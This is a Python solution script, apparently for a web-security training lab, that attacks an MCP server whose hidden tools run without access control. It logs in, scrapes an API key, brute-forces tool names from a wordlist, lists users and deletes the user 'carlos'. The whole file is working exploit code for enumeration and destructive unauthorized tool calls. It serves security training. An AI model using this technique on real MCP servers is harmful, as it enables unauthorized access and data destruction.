"""
Lab 03 – MCP server hides tools without restricting them

tools/list only advertises 3 tools. Hidden tools (delete_user, list_users)
exist on the server but are omitted from the listing — security through obscurity.
They execute normally when called directly with no access control.

Strategy: brute-force tool names and detect hits by response type:
  - "Tool not found" in error.data → doesn't exist
  - anything else → exists (may need arguments)
"""

import requests

LAB_HOST = "YOUR_LAB_HOST"
BASE_URL = f"https://{LAB_HOST}"
MCP_URL = f"{BASE_URL}/mcp"

TOOL_CANDIDATES = [
    "delete_user", "remove_user", "delete_account",
    "list_users", "list_accounts", "get_users", "get_all_users",
    "update_email", "change_email", "update_account",
    "change_password", "reset_password",
    "admin", "admin_panel", "debug", "server_info",
    "update_role", "set_role", "make_admin",
]


def get_api_key(username="wiener", password="peter"):
    s = requests.Session()
    r = s.get(f"{BASE_URL}/login")
    csrf = r.text.split('name="csrf" value="')[1].split('"')[0]
    s.post(f"{BASE_URL}/login", data={"csrf": csrf, "username": username, "password": password})
    return s.get(f"{BASE_URL}/my-account").text.split("Your API Key is: ")[1].split("<")[0].strip()


def mcp(api_key, method, params, req_id):
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json, text/event-stream",
        "Authorization": f"Bearer {api_key}",
    }
    return requests.post(MCP_URL, headers=headers, json={
        "jsonrpc": "2.0", "id": req_id, "method": method, "params": params
    }).json()


def is_tool_found(response):
    if "error" in response:
        return "Tool not found" not in response["error"].get("data", "")
    return True


if __name__ == "__main__":
    api_key = get_api_key()
    print(f"[+] API key: {api_key}")

    mcp(api_key, "initialize", {
        "protocolVersion": "2025-06-18",
        "capabilities": {},
        "clientInfo": {"name": "repeater", "version": "1.0"},
    }, 1)

    # Enumerate hidden tools
    print("[*] Enumerating hidden tool names...")
    hidden = []
    for i, name in enumerate(TOOL_CANDIDATES, start=2):
        r = mcp(api_key, "tools/call", {"name": name, "arguments": {}}, i)
        if is_tool_found(r):
            print(f"[+] Found hidden tool: {name}")
            hidden.append(name)
        else:
            print(f"    miss: {name}")

    print(f"\n[+] Hidden tools: {hidden}")

    # list_users to confirm carlos exists
    if "list_users" in hidden:
        r = mcp(api_key, "tools/call", {"name": "list_users", "arguments": {}}, 100)
        print(f"[+] Users: {r['result']['content'][0]['text']}")

    # delete_user carlos
    if "delete_user" in hidden:
        r = mcp(api_key, "tools/call", {"name": "delete_user", "arguments": {"username": "carlos"}}, 101)
        print(f"[+] delete_user carlos: {r['result']['content'][0]['text']}")
